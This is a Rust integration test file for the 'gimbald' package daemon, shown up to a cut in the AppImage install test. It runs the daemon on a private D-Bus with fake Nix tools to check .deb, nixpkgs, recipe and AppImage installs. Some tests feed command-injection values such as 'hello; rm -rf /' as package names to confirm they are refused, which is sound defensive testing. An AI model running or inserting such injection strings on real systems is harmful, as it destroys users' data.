// SPDX-License-Identifier: GPL-3.0-or-later
//! gimbald end to end, on a private dbus-daemon (started and stopped here by
//! PID), with tests/fixtures' fake nix-store and nixos-rebuild, and real
//! `.deb` files built with dpkg-deb. Nothing touches the system bus, Nix or
//! /etc.

use std::path::{Path, PathBuf};
use std::process::{Child, Command, Stdio};
use std::time::{Duration, Instant};

use gm_core::apps::{Apps, Mode};
use gm_system::{Client, Event};

fn scratch(name: &str) -> PathBuf {
    let unique = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap()
        .as_nanos();
    let dir = std::env::temp_dir().join(format!(
        "gimbal-gimbald-test-{name}-{}-{unique}",
        std::process::id()
    ));
    std::fs::create_dir_all(&dir).unwrap();
    dir
}

fn fixture(name: &str) -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("tests/fixtures")
        .join(name)
}

/// The mount table of a computer with one drive.
const ROOT_MOUNT: &str = "26 1 0:24 /@ / rw,relatime shared:1 - btrfs /dev/nvme0n1p2 rw\n";

/// A private bus and a gimbald on it; both stopped when dropped. With
/// `Setup::activated`, the bus starts gimbald itself on a call (D-Bus
/// activation, as on the system), each start recorded in `pids`.
struct Setup {
    dir: PathBuf,
    bus: Child,
    daemon: Option<Child>,
    address: String,
}

impl Drop for Setup {
    fn drop(&mut self) {
        if let Some(d) = self.daemon.as_mut() {
            let _ = d.kill();
            let _ = d.wait();
        }
        for pid in self.pids() {
            let _ = Command::new("kill")
                .arg("-9")
                .arg(pid.to_string())
                .stderr(Stdio::null())
                .status();
        }
        let _ = self.bus.kill();
        let _ = self.bus.wait();
        let _ = std::fs::remove_dir_all(&self.dir);
    }
}

/// Starts a dbus-daemon and reads its address.
fn start_bus(args: &[&str]) -> (Child, String) {
    let mut bus = Command::new("dbus-daemon")
        .args(args)
        .args(["--nofork", "--nopidfile", "--print-address=1"])
        .stdout(Stdio::piped())
        .spawn()
        .expect("dbus-daemon");
    let mut address = String::new();
    {
        use std::io::BufRead;
        let out = bus.stdout.as_mut().unwrap();
        std::io::BufReader::new(out)
            .read_line(&mut address)
            .unwrap();
    }
    (bus, address.trim().to_string())
}

impl Setup {
    fn new(name: &str) -> Setup {
        Setup::start(name, false)
    }

    /// With a fake system profile (H1): generation 1 is a fake system with
    /// kernel `linux-1`, and the fake rebuild adds a generation whenever
    /// the system changes. `booted` and `current` are links to generation 1's
    /// system, as after a normal start.
    fn with_profile(name: &str) -> Setup {
        Setup::start(name, true)
    }

    fn start(name: &str, profile: bool) -> Setup {
        let dir = scratch(name);
        for sub in ["config", "state", "gcroots", "profiles"] {
            std::fs::create_dir_all(dir.join(sub)).unwrap();
        }
        // A link, so a test can take the program away.
        std::os::unix::fs::symlink(fixture("fake-nixos-rebuild"), dir.join("nixos-rebuild"))
            .unwrap();
        let mut extra: Vec<(&str, PathBuf)> = Vec::new();
        if profile {
            let first = dir.join("state/systems/0000-first-gimbal-system");
            let ok = Command::new(fixture("fake-system"))
                .arg(&first)
                .arg("linux-1")
                .status()
                .unwrap()
                .success();
            assert!(ok);
            std::os::unix::fs::symlink(&first, dir.join("profiles/system-1-link")).unwrap();
            std::os::unix::fs::symlink("system-1-link", dir.join("profiles/system")).unwrap();
            std::os::unix::fs::symlink(&first, dir.join("booted")).unwrap();
            extra.push(("GIMBALD_PROFILE", dir.join("profiles/system")));
            // A boot menu as nixpkgs writes it (M27): gimbald names its
            // entries after each record.
            let mut menu = String::from(
                "timeout: 5\n\n# Gimbal OS boot entries start here\n/Gimbal OS\ncomment: Generation 1, Gimbal OS (Linux 7.3.6), built on x\nprotocol: linux\n/+Gimbal OS generations\n",
            );
            for n in (1..=4).rev() {
                menu.push_str(&format!("//Generation {n}\ncomment: Gimbal OS (Linux 7.3.6), built on x\nprotocol: linux\n"));
            }
            menu.push_str("\n# Gimbal OS boot entries end here\n");
            std::fs::write(dir.join("limine.conf"), menu).unwrap();
            extra.push(("GIMBALD_LIMINE_CONF", dir.join("limine.conf")));
            extra.push(("GIMBALD_BOOTED", dir.join("booted")));
            extra.push(("GIMBALD_NIX_ENV", fixture("fake-nix-env")));
        }
        for (var, tool) in [
            ("GIMBALD_MOUNT", "fake-mount"),
            ("GIMBALD_UMOUNT", "fake-umount"),
            ("GIMBALD_FINDMNT", "fake-findmnt"),
            ("GIMBALD_BLKID", "fake-blkid"),
            ("GIMBALD_CRYPTSETUP", "fake-cryptsetup"),
            ("GIMBALD_NTFS_PROBE", "fake-ntfs-probe"),
            ("GIMBALD_SYSTEMCTL", "fake-systemctl"),
            ("GIMBALD_CHPASSWD", "fake-chpasswd"),
            ("GIMBALD_SMBPASSWD", "fake-smbpasswd"),
            ("GIMBALD_CHAGE", "fake-chage"),
            ("GIMBALD_LOGINCTL", "fake-loginctl"),
            ("GIMBALD_SNAPSHOTS_TOOL", "fake-gimbal-snapshots"),
        ] {
            extra.push((var, fixture(tool)));
        }
        extra.push(("GIMBALD_FLATPAK", dir.join("flatpak/flatpak")));
        extra.push(("GIMBALD_BY_UUID", dir.join("by-uuid")));
        extra.push(("GIMBALD_MAPPER_DIR", dir.join("mapper")));
        extra.push(("GIMBALD_EVDEV_LST", fixture("evdev.lst")));
        // M11: the accounts (kyle is the main one, uid 1000) and homes.
        std::fs::create_dir_all(dir.join("home")).unwrap();
        std::fs::write(
            dir.join("passwd"),
            "root:x:0:0:System administrator:/root:/bin/sh\nkyle:x:1000:100:Kyle:/home/kyle:/bin/bash\nbob:x:1005:100:Bob:/home/bob:/bin/bash\nnixbld1:x:30001:30000::/var/empty:/bin/nologin\n",
        )
        .unwrap();
        extra.push(("GIMBALD_PASSWD", dir.join("passwd")));
        std::fs::write(dir.join("mountinfo"), ROOT_MOUNT).unwrap();
        extra.push(("GIMBALD_MOUNTINFO", dir.join("mountinfo")));
        extra.push(("GIMBALD_HOME_ROOT", dir.join("home")));
        extra.push((
            "GIMBALD_I18N",
            std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../gm-core/testdata/i18n"),
        ));
        let (bus, address) = start_bus(&["--session"]);
        let daemon = Command::new(env!("CARGO_BIN_EXE_gimbald"))
            .arg("--test-session")
            .envs(extra)
            .env("DBUS_SESSION_BUS_ADDRESS", &address)
            .env("GIMBALD_CONFIG_DIR", dir.join("config"))
            .env("GIMBALD_STATE_DIR", dir.join("state"))
            .env("GIMBALD_GCROOTS", dir.join("gcroots"))
            .env("GIMBALD_REBUILD", dir.join("nixos-rebuild"))
            .env("GIMBALD_NIX_STORE", fixture("fake-nix-store"))
            .env("GIMBALD_NIX", fixture("fake-nix"))
            .env("GIMBALD_NIX_INDEX", fixture("nixpkgs-apps.json"))
            .env("GIMBALD_NIX_PACKAGES", fixture("nixpkgs-packages.json"))
            .env("GIMBALD_GIT", fixture("fake-git"))
            .env("GIMBALD_KERNEL_RELEASE", "7.3.6")
            .spawn()
            .expect("gimbald");
        Setup {
            dir,
            bus,
            daemon: Some(daemon),
            address,
        }
    }

    /// A private bus that starts gimbald itself on the first call, and again
    /// after it exits (P1b). `env` adds `GIMBALD_*` settings. A file
    /// `closing-once` makes the next gimbald answer its first call with
    /// `Error.Restarting`. Each gimbald's PID goes to `pids` and its exit
    /// status to `exits`.
    fn activated(name: &str, env: &[(&str, &str)]) -> Setup {
        let dir = scratch(name);
        for sub in ["config", "state", "gcroots", "services"] {
            std::fs::create_dir_all(dir.join(sub)).unwrap();
        }
        let mut exports = vec![
            (
                "GIMBALD_CONFIG_DIR",
                dir.join("config").display().to_string(),
            ),
            ("GIMBALD_STATE_DIR", dir.join("state").display().to_string()),
            ("GIMBALD_GCROOTS", dir.join("gcroots").display().to_string()),
            (
                "GIMBALD_REBUILD",
                fixture("fake-nixos-rebuild").display().to_string(),
            ),
            (
                "GIMBALD_NIX_STORE",
                fixture("fake-nix-store").display().to_string(),
            ),
            ("GIMBALD_NIX", fixture("fake-nix").display().to_string()),
            (
                "GIMBALD_NIX_INDEX",
                fixture("nixpkgs-apps.json").display().to_string(),
            ),
            (
                "GIMBALD_NIX_PACKAGES",
                fixture("nixpkgs-packages.json").display().to_string(),
            ),
        ];
        for (k, v) in env {
            exports.push((k, v.to_string()));
        }
        let mut script = String::from("#!/bin/sh\n");
        for (k, v) in &exports {
            script.push_str(&format!("export {k}='{v}'\n"));
        }
        let d = dir.display();
        script.push_str(&format!(
            "[ -n \"$DBUS_SESSION_BUS_ADDRESS\" ] || export DBUS_SESSION_BUS_ADDRESS=\"$DBUS_STARTER_ADDRESS\"\n\
             if [ -e '{d}/closing-once' ]; then rm -f '{d}/closing-once'; export GIMBALD_TEST_CLOSING=1; fi\n\
             '{}' --test-session &\n\
             echo $! >> '{d}/pids'\n\
             wait $!\n\
             echo $? >> '{d}/exits'\n",
            env!("CARGO_BIN_EXE_gimbald")
        ));
        let wrapper = dir.join("gimbald.sh");
        gm_system::write_script(&wrapper, &script).unwrap();
        std::fs::write(
            dir.join("services/io.github.kcanady21.Gimbal1.service"),
            format!(
                "[D-BUS Service]\nName=io.github.kcanady21.Gimbal1\nExec={}\n",
                wrapper.display()
            ),
        )
        .unwrap();
        let conf = dir.join("bus.conf");
        std::fs::write(
            &conf,
            format!(
                r#"<!DOCTYPE busconfig PUBLIC "-//freedesktop//DTD D-BUS Bus Configuration 1.0//EN"
 "http://www.freedesktop.org/standards/dbus/1.0/busconfig.dtd">
<busconfig>
  <type>session</type>
  <listen>unix:tmpdir={tmp}</listen>
  <auth>EXTERNAL</auth>
  <servicedir>{services}</servicedir>
  <policy context="default">
    <allow send_destination="*" eavesdrop="true"/>
    <allow eavesdrop="true"/>
    <allow own="*"/>
  </policy>
</busconfig>
"#,
                tmp = std::env::temp_dir().display(),
                services = dir.join("services").display()
            ),
        )
        .unwrap();
        let (bus, address) = start_bus(&[&format!("--config-file={}", conf.display())]);
        Setup {
            dir,
            bus,
            daemon: None,
            address,
        }
    }

    /// The gimbalds the bus started, oldest first.
    fn pids(&self) -> Vec<u32> {
        std::fs::read_to_string(self.dir.join("pids"))
            .unwrap_or_default()
            .lines()
            .filter_map(|l| l.trim().parse().ok())
            .collect()
    }

    /// The exit statuses of the gimbalds that ended.
    fn exits(&self) -> Vec<String> {
        std::fs::read_to_string(self.dir.join("exits"))
            .unwrap_or_default()
            .lines()
            .map(str::to_string)
            .collect()
    }

    /// Waits until `n` gimbalds have exited.
    fn wait_exits(&self, n: usize, within: Duration) {
        let start = Instant::now();
        while self.exits().len() < n {
            assert!(
                start.elapsed() < within,
                "gimbald didn't exit: pids {:?}, exits {:?}",
                self.pids(),
                self.exits()
            );
            std::thread::sleep(Duration::from_millis(50));
        }
    }

    /// Runs `f` with a client on the private bus, in this test's own main
    /// context (tests run on several threads).
    fn with<T>(&self, f: impl AsyncFnOnce(Client) -> T) -> T {
        let ctx = glib::MainContext::new();
        ctx.with_thread_default(|| {
            ctx.block_on(async {
                let bus = gio::DBusConnection::for_address_future(
                    &self.address,
                    gio::DBusConnectionFlags::AUTHENTICATION_CLIENT
                        | gio::DBusConnectionFlags::MESSAGE_BUS_CONNECTION,
                    None,
                )
                .await
                .expect("connect to the private bus");
                let client = Client::on(bus);
                let start = Instant::now();
                while client.busy().await.is_err() {
                    assert!(
                        start.elapsed() < Duration::from_secs(10),
                        "gimbald never came up"
                    );
                    glib::timeout_future(Duration::from_millis(50)).await;
                }
                f(client).await
            })
        })
        .unwrap()
    }

    /// Runs `f` with a plain connection to the private bus, without waiting
    /// for (or starting) gimbald.
    fn raw<T>(&self, f: impl AsyncFnOnce(gio::DBusConnection) -> T) -> T {
        let ctx = glib::MainContext::new();
        ctx.with_thread_default(|| {
            ctx.block_on(async {
                let bus = gio::DBusConnection::for_address_future(
                    &self.address,
                    gio::DBusConnectionFlags::AUTHENTICATION_CLIENT
                        | gio::DBusConnectionFlags::MESSAGE_BUS_CONNECTION,
                    None,
                )
                .await
                .expect("connect to the private bus");
                f(bus).await
            })
        })
        .unwrap()
    }

    fn apps(&self) -> Apps {
        gm_system::installed(&self.dir.join("config")).unwrap()
    }

    fn root(&self, id: &str) -> Option<PathBuf> {
        std::fs::read_link(self.dir.join("gcroots").join(id)).ok()
    }

    /// An AppImage: a fake ELF runtime (gm-core's fixture builder) and a real
    /// SquashFS image made with mksquashfs, holding a desktop file named
    /// `<id>.desktop` and metainfo with `version`.
    fn appimage(&self, id: &str, name: &str, version: &str, kind: u8) -> PathBuf {
        let app = self.dir.join(format!("appdir-{id}-{version}"));
        std::fs::create_dir_all(app.join("usr/share/applications")).unwrap();
        std::fs::create_dir_all(app.join("usr/share/metainfo")).unwrap();
        std::fs::write(
            app.join(format!("usr/share/applications/{id}.desktop")),
            format!("[Desktop Entry]\nName={name}\nComment=A test app\nExec=app\n"),
        )
        .unwrap();
        std::fs::write(
            app.join(format!("usr/share/metainfo/{id}.metainfo.xml")),
            format!("<component><developer_name>Test Vendor</developer_name><releases><release version=\"{version}\"/></releases></component>"),
        )
        .unwrap();
        std::os::unix::fs::symlink(
            format!("usr/share/applications/{id}.desktop"),
            app.join(format!("{id}.desktop")),
        )
        .unwrap();
        let image = self.dir.join(format!("{id}-{version}.sqfs"));
        let ok = Command::new("mksquashfs")
            .arg(&app)
            .arg(&image)
            .args(["-quiet", "-all-root", "-noappend"])
            .stdout(Stdio::null())
            .status()
            .expect("mksquashfs (squashfs-tools)")
            .success();
        assert!(ok);
        let (mut bytes, _) = gm_core::appimage::testing::fake_runtime(
            kind,
            &[(
                ".upd_info",
                b"gh-releases-zsync|vendor|app|latest|App-*.AppImage.zsync\0",
            )],
            &[],
        );
        bytes.extend(std::fs::read(&image).unwrap());
        let out = self.dir.join(format!("{name}-{version}-x86_64.AppImage"));
        std::fs::write(&out, bytes).unwrap();
        out
    }

    /// A real `.deb`, built with dpkg-deb.
    fn deb(&self, package: &str, version: &str, arch: &str) -> PathBuf {
        let root = self.dir.join(format!("build-{package}-{version}"));
        std::fs::create_dir_all(root.join("DEBIAN")).unwrap();
        std::fs::create_dir_all(root.join("usr/bin")).unwrap();
        std::fs::write(
            root.join("DEBIAN/control"),
            format!(
                "Package: {package}\nVersion: {version}\nArchitecture: {arch}\nMaintainer: Test Vendor <t@example.com>\nDepends: libgtk-3-0 (>= 3.0), libnss3 | libnss3-tools\nDescription: {package} for tests\n A test package.\n"
            ),
        )
        .unwrap();
        std::fs::write(root.join("usr/bin").join(package), "#!/bin/sh\necho hi\n").unwrap();
        let out = self.dir.join(format!("{package}_{version}_{arch}.deb"));
        let status = Command::new("dpkg-deb")
            .args(["--build", "--root-owner-group"])
            .arg(&root)
            .arg(&out)
            .stdout(Stdio::null())
            .status()
            .unwrap();
        assert!(status.success());
        out
    }
}

#[test]
fn a_deb_installs_and_is_recorded_with_its_store_copy() {
    let s = Setup::new("install");
    let deb = s.deb("hello-app", "1.2-3", "amd64");
    let mut events = Vec::new();
    let outcome = s.with(async |c| {
        c.install_deb(&deb, "https://example.com/hello.deb", |e| events.push(e))
            .await
            .unwrap()
    });
    assert!(outcome.ok, "{}", outcome.message);
    assert_eq!(
        outcome.message,
        "Installed hello-app for tests (hello-app), version 1.2-3."
    );
    let apps = s.apps();
    let app = apps.deb("hello-app").unwrap();
    assert_eq!(app.version, "1.2-3");
    assert_eq!(app.mode, Mode::Patch);
    assert_eq!(app.file, "hello-app_1.2-3_amd64.deb");
    assert_eq!(app.url.as_deref(), Some("https://example.com/hello.deb"));
    assert_eq!(app.depends, ["libgtk-3-0", "libnss3"]);
    assert_eq!(app.sha256.len(), 64);
    let root = s.root("hello-app").expect("a GC root");
    assert!(
        root.to_string_lossy()
            .ends_with("-hello-app_1.2-3_amd64.deb")
    );
    assert!(
        events
            .iter()
            .any(|e| matches!(e, Event::Log(l) if l.starts_with("building '")))
    );
    assert!(
        events
            .iter()
            .any(|e| matches!(e, Event::Progress(f, _) if *f > 0.2))
    );
    // The incoming copy is gone; the job log is kept.
    assert_eq!(
        std::fs::read_dir(s.dir.join("state/incoming"))
            .unwrap()
            .count(),
        0
    );
    assert!(s.dir.join("state/logs/job-1.log").exists());
    // Not busy afterwards.
    assert!(!s.with(async |c| c.busy().await.unwrap()));
}

#[test]
fn a_failed_patch_build_retries_in_compatibility_mode() {
    let s = Setup::new("fhs");
    let deb = s.deb("needs-fhs", "1", "amd64");
    let outcome = s.with(async |c| c.install_deb(&deb, "", |_| {}).await.unwrap());
    assert!(outcome.ok, "{}", outcome.message);
    assert!(outcome.message.ends_with("in compatibility mode."));
    assert_eq!(s.apps().deb("needs-fhs").unwrap().mode, Mode::Fhs);
    let rebuilds = std::fs::read_to_string(s.dir.join("state/rebuilds")).unwrap();
    assert_eq!(rebuilds.matches("--- rebuild").count(), 2);
}

#[test]
fn compatibility_mode_by_hand_sticks_through_an_update_and_back() {
    let s = Setup::new("mode");
    let deb = s.deb("hello-app", "1", "amd64");
    s.with(async |c| assert!(c.install_deb(&deb, "", |_| {}).await.unwrap().ok));
    let o = s.with(async |c| c.set_deb_mode("hello-app", "fhs", |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert_eq!(
        o.message,
        "hello-app for tests (hello-app) now runs in compatibility mode."
    );
    let app = s.apps().deb("hello-app").cloned().unwrap();
    assert!(app.mode == Mode::Fhs && app.mode_chosen);
    // An update (a newer file) keeps it, with one rebuild.
    let newer = s.deb("hello-app", "2", "amd64");
    let before = std::fs::read_to_string(s.dir.join("state/rebuilds")).unwrap();
    let o = s.with(async |c| c.install_deb(&newer, "", |_| {}).await.unwrap());
    assert!(
        o.message.ends_with("in compatibility mode, as you chose."),
        "{}",
        o.message
    );
    let after = std::fs::read_to_string(s.dir.join("state/rebuilds")).unwrap();
    assert_eq!(
        after.matches("--- rebuild").count() - before.matches("--- rebuild").count(),
        1
    );
    let app = s.apps().deb("hello-app").cloned().unwrap();
    assert!(app.version == "2" && app.mode == Mode::Fhs && app.mode_chosen);
    // Back to normal: the default again.
    let o = s.with(async |c| c.set_deb_mode("hello-app", "patch", |_| {}).await.unwrap());
    assert_eq!(
        o.message,
        "hello-app for tests (hello-app) now runs in normal mode."
    );
    let app = s.apps().deb("hello-app").cloned().unwrap();
    assert!(app.mode == Mode::Patch && !app.mode_chosen);
    assert!(
        !std::fs::read_to_string(s.dir.join("config/apps.json"))
            .unwrap()
            .contains("modeChosen")
    );
}

#[test]
fn a_mode_that_doesnt_build_is_put_back_and_unknowns_are_refused() {
    let s = Setup::new("mode-fails");
    let deb = s.deb("no-fhs", "1", "amd64");
    s.with(async |c| assert!(c.install_deb(&deb, "", |_| {}).await.unwrap().ok));
    let before = std::fs::read_to_string(s.dir.join("config/apps.json")).unwrap();
    let o = s.with(async |c| c.set_deb_mode("no-fhs", "fhs", |_| {}).await.unwrap());
    assert!(!o.ok);
    assert!(
        o.message
            .starts_with("Couldn't switch no-fhs for tests (no-fhs) to compatibility mode."),
        "{}",
        o.message
    );
    assert_eq!(
        std::fs::read_to_string(s.dir.join("config/apps.json")).unwrap(),
        before
    );
    let o = s.with(async |c| c.set_deb_mode("nothing", "fhs", |_| {}).await.unwrap());
    assert_eq!(o.message, "“nothing” isn't an imported .deb.");
    let o = s.with(async |c| c.set_deb_mode("no-fhs", "wine", |_| {}).await.unwrap());
    assert_eq!(o.message, "“wine” isn't a mode Gimbal knows.");
}

#[test]
fn a_failed_install_puts_everything_back() {
    let s = Setup::new("broken");
    let good = s.deb("hello-app", "1", "amd64");
    let broken = s.deb("broken", "1", "amd64");
    s.with(async |c| assert!(c.install_deb(&good, "", |_| {}).await.unwrap().ok));
    let before = std::fs::read_to_string(s.dir.join("config/apps.json")).unwrap();
    let outcome = s.with(async |c| c.install_deb(&broken, "", |_| {}).await.unwrap());
    assert!(!outcome.ok);
    assert!(
        outcome
            .message
            .starts_with("Couldn't install broken for tests")
    );
    assert_eq!(
        std::fs::read_to_string(s.dir.join("config/apps.json")).unwrap(),
        before,
        "apps.json is back as it was"
    );
    assert!(s.root("broken").is_none(), "no GC root left behind");
    assert!(s.root("hello-app").is_some());
}

#[test]
fn removing_an_app_drops_it_and_its_root() {
    let s = Setup::new("remove");
    let deb = s.deb("hello-app", "1", "amd64");
    s.with(async |c| assert!(c.install_deb(&deb, "", |_| {}).await.unwrap().ok));
    let outcome = s.with(async |c| c.remove("hello-app", |_| {}).await.unwrap());
    assert!(outcome.ok, "{}", outcome.message);
    assert!(s.apps().debs.is_empty());
    assert!(s.root("hello-app").is_none());
    let again = s.with(async |c| c.remove("hello-app", |_| {}).await.unwrap());
    assert_eq!(again.message, "“hello-app” isn't installed.");
}

#[test]
fn files_that_arent_usable_debs_are_refused() {
    let s = Setup::new("refuse");
    let junk = s.dir.join("junk.deb");
    std::fs::write(&junk, b"not a package").unwrap();
    let outcome = s.with(async |c| c.install_deb(&junk, "", |_| {}).await.unwrap());
    assert!(!outcome.ok);
    assert_eq!(
        outcome.message,
        "That file isn't a .deb package Gimbal can read."
    );
    let arm = s.deb("arm-app", "1", "arm64");
    let outcome = s.with(async |c| c.install_deb(&arm, "", |_| {}).await.unwrap());
    assert!(outcome.message.contains("arm64"));
    assert!(!s.dir.join("config/apps.json").exists(), "nothing written");
    assert!(!s.dir.join("state/rebuilds").exists(), "no rebuild ran");
}

#[test]
fn one_job_at_a_time() {
    let s = Setup::new("busy");
    std::fs::write(s.dir.join("state/slow"), "").unwrap();
    let (first, second) = s.with(async |c| {
        let c = std::rc::Rc::new(c);
        let ctx = glib::MainContext::ref_thread_default();
        let slow = {
            let c = c.clone();
            ctx.spawn_local(async move { c.apply(|_| {}).await })
        };
        let quick = {
            let c = c.clone();
            ctx.spawn_local(async move {
                glib::timeout_future(Duration::from_millis(500)).await;
                c.apply(|_| {}).await
            })
        };
        (slow.await.unwrap(), quick.await.unwrap())
    });
    assert!(first.unwrap().ok);
    let err = second.unwrap_err();
    assert!(
        err.starts_with("Gimbal is already making a change"),
        "{err}"
    );
}

/// P5b, F14: search can install any top-level package in the system's
/// package list, recording unfree ones by pname; never one needing setup,
/// a nested one, or one the list doesn't have.
#[test]
fn any_listed_package_installs_from_search() {
    let s = Setup::new("search");
    let outcome = s.with(async |c| {
        c.install_nixpkgs("localsend", "", gm_core::apps::Channel::Stable, |_| {})
            .await
            .unwrap()
    });
    assert!(outcome.ok, "{}", outcome.message);
    assert_eq!(
        outcome.message,
        "Installed localsend, version 1.18.0, from NixOS."
    );
    let app = s.apps().nix("localsend").cloned().unwrap();
    assert!(!app.unfree);
    assert_eq!(app.pname, "localsend");

    let outcome = s.with(async |c| {
        c.install_nixpkgs("unrar", "", gm_core::apps::Channel::Stable, |_| {})
            .await
            .unwrap()
    });
    assert!(outcome.ok, "{}", outcome.message);
    let app = s.apps().nix("unrar").cloned().unwrap();
    assert!(app.unfree);
    assert_eq!(app.pname, "unrar");

    // A hand-listed nested attribute (the Flathub list) still installs.
    let outcome = s.with(async |c| {
        c.install_nixpkgs(
            "kdePackages.okular",
            "org.kde.okular",
            gm_core::apps::Channel::Stable,
            |_| {},
        )
        .await
        .unwrap()
    });
    assert!(outcome.ok, "{}", outcome.message);
    assert_eq!(s.apps().nix("kdePackages.okular").unwrap().name, "Okular");

    for (attr, why) in [
        ("steam", "needs more setup than installing a package"),
        (
            "kdePackages.dolphin",
            "isn't one of the NixOS apps Gimbal offers",
        ),
        (
            "no-such-package",
            "isn't one of the NixOS apps Gimbal offers",
        ),
    ] {
        let refused = s.with(async |c| {
            c.install_nixpkgs(attr, "", gm_core::apps::Channel::Stable, |_| {})
                .await
                .unwrap()
        });
        assert!(!refused.ok, "{attr}");
        assert!(refused.message.contains(why), "{attr}: {}", refused.message);
    }
    assert_eq!(s.apps().nixpkgs.len(), 3);
}

#[test]
fn the_nixos_version_installs_only_from_the_index_and_removes() {
    let s = Setup::new("nixpkgs");
    let outcome = s.with(async |c| {
        c.install_nixpkgs("vscode", "code", gm_core::apps::Channel::Stable, |_| {})
            .await
            .unwrap()
    });
    assert!(outcome.ok, "{}", outcome.message);
    assert_eq!(
        outcome.message,
        "Installed Visual Studio Code, version 1.95.3, from NixOS."
    );
    let apps = s.apps();
    let app = apps.nix("vscode").unwrap();
    assert_eq!(app.instead_of, "code");
    assert_eq!(app.version, "1.95.3");

    let refused = s.with(async |c| {
        c.install_nixpkgs(
            "hello; rm -rf /",
            "",
            gm_core::apps::Channel::Stable,
            |_| {},
        )
        .await
        .unwrap()
    });
    assert!(!refused.ok);
    assert!(
        refused
            .message
            .contains("isn't one of the NixOS apps Gimbal offers")
    );

    let removed = s.with(async |c| c.remove("vscode", |_| {}).await.unwrap());
    assert!(removed.ok, "{}", removed.message);
    assert_eq!(removed.message, "Removed Visual Studio Code.");
    assert!(s.apps().nixpkgs.is_empty());
}

fn t(
    id: &str,
    debs: &[&str],
    packages: &[&str],
    libraries: &[&str],
) -> gm_core::apps::TranslatedApp {
    let v = |x: &[&str]| x.iter().map(|d| d.to_string()).collect::<Vec<_>>();
    gm_core::apps::TranslatedApp {
        id: id.into(),
        name: id.trim_start_matches("command-").into(),
        instead_of: if id == "command-demo" {
            "demo.example/install.sh".into()
        } else {
            String::new()
        },
        debs: v(debs),
        packages: v(packages),
        libraries: v(libraries),
    }
}

#[test]
fn a_recipe_is_set_up_for_the_caller_and_taken_off_again() {
    let s = Setup::new("recipe");
    let me = std::process::Command::new("id")
        .arg("-un")
        .output()
        .map(|o| String::from_utf8_lossy(&o.stdout).trim().to_string())
        .unwrap();
    let outcome = s.with(async |c| {
        c.install_recipe(
            "docker",
            "get.docker.com",
            gm_core::apps::Channel::Stable,
            |_| {},
        )
        .await
        .unwrap()
    });
    assert!(outcome.ok, "{}", outcome.message);
    assert_eq!(outcome.message, "Set up Docker.");
    let apps = s.apps();
    let r = apps.recipe("docker").unwrap();
    assert_eq!(r.users, [me], "the caller, from the bus");
    assert_eq!(r.instead_of, "get.docker.com");

    let again = s.with(async |c| {
        c.install_recipe("docker", "", gm_core::apps::Channel::Stable, |_| {})
            .await
            .unwrap()
    });
    assert!(again.ok);
    assert_eq!(again.message, "Docker is already set up for you.");

    let refused = s.with(async |c| {
        c.install_recipe("rootkit", "", gm_core::apps::Channel::Stable, |_| {})
            .await
            .unwrap()
    });
    assert!(!refused.ok);
    assert!(refused.message.contains("isn't one of Gimbal's recipes"));

    let removed = s.with(async |c| c.remove("docker", |_| {}).await.unwrap());
    assert!(removed.ok, "{}", removed.message);
    assert_eq!(removed.message, "Removed Docker.");
    assert!(s.apps().recipes.is_empty());
}

#[test]
fn translated_packages_install_only_known_debian_names() {
    let s = Setup::new("translated");
    let outcome = s.with(async |c| {
        c.install_translated(
            &t("command-demo", &["git", "libfuse3-4", "libc6"], &[], &[]),
            |_| {},
        )
        .await
        .unwrap()
    });
    assert!(outcome.ok, "{}", outcome.message);
    let apps = s.apps();
    let got = apps.translated("command-demo").unwrap();
    assert_eq!(
        got.debs,
        ["git", "libfuse3-4"],
        "base names aren't recorded"
    );
    assert_eq!(got.instead_of, "demo.example/install.sh");

    let refused = s.with(async |c| {
        c.install_translated(&t("command-x", &["git", "evil"], &[], &[]), |_| {})
            .await
            .unwrap()
    });
    assert!(!refused.ok);
    assert!(refused.message.contains("evil"));
    let bad_id = s.with(async |c| {
        c.install_translated(&t("vscode", &["git"], &[], &[]), |_| {})
            .await
            .unwrap()
    });
    assert!(!bad_id.ok);

    let removed = s.with(async |c| c.remove("command-demo", |_| {}).await.unwrap());
    assert!(removed.ok, "{}", removed.message);
    assert!(s.apps().translated.is_empty());
}

#[test]
fn the_assistants_picks_are_checked_against_nixpkgs() {
    let s = Setup::new("attrs");
    let strs = |v: &[&str]| v.iter().map(|d| d.to_string()).collect::<Vec<_>>();
    let ok = s.with(async |c| {
        c.install_translated(&t("command-web", &[], &["nginx"], &["gtk4"]), |_| {})
            .await
            .unwrap()
    });
    assert!(ok.ok, "{}", ok.message);
    let got = s.apps().translated("command-web").unwrap().clone();
    assert_eq!(
        (got.packages, got.libraries),
        (strs(&["nginx"]), strs(&["gtk4"]))
    );
    for (attr, says) in [
        ("unfreeapp", "isn't free software"),
        ("brokenapp", "marked broken"),
        ("madeup", "has no package"),
        ("x; rm -rf /", "isn't a package name"),
    ] {
        let refused = s.with(async |c| {
            c.install_translated(&t("command-x", &[], &[attr], &[]), |_| {})
                .await
                .unwrap()
        });
        assert!(!refused.ok, "{attr}");
        assert!(
            refused.message.contains(says),
            "{attr}: {}",
            refused.message
        );
    }
    assert!(
        s.apps().translated("command-x").is_none(),
        "nothing written"
    );
}

#[test]
fn the_preview_reads_a_deb_without_root() {
    let s = Setup::new("preview");
    let deb = s.deb("hello-app", "2.0", "amd64");
    let p = gm_system::inspect_deb(&deb, "dpkg-deb").unwrap();
    assert_eq!(p.control.package, "hello-app");
    assert_eq!(p.control.version, "2.0");
    assert!(p.problem.is_none());
    assert!(p.scripts.is_empty());
    assert!(p.size > 0);
    let arm = s.deb("arm-app", "1", "arm64");
    assert!(
        gm_system::inspect_deb(&arm, "dpkg-deb")
            .unwrap()
            .problem
            .unwrap()
            .contains("arm64")
    );
    let junk = s.dir.join("junk.deb");
    std::fs::write(&junk, b"nope").unwrap();
    assert!(gm_system::inspect_deb(&junk, "dpkg-deb").is_err());
}

#[test]
fn an_appimage_installs_with_its_store_copy_and_update_information() {
    let s = Setup::new("appimage");
    let file = s.appimage("org.example.Tool", "Example Tool", "2.4.1", 2);
    let outcome = s.with(async |c| {
        c.install_appimage(&file, "https://example.com/Tool.AppImage", |_| {})
            .await
            .unwrap()
    });
    assert!(outcome.ok, "{}", outcome.message);
    assert_eq!(outcome.message, "Installed Example Tool, version 2.4.1.");
    let apps = s.apps();
    let app = apps.appimage("org.example.Tool").unwrap();
    assert_eq!(app.name, "Example Tool");
    assert_eq!(app.publisher, "Test Vendor");
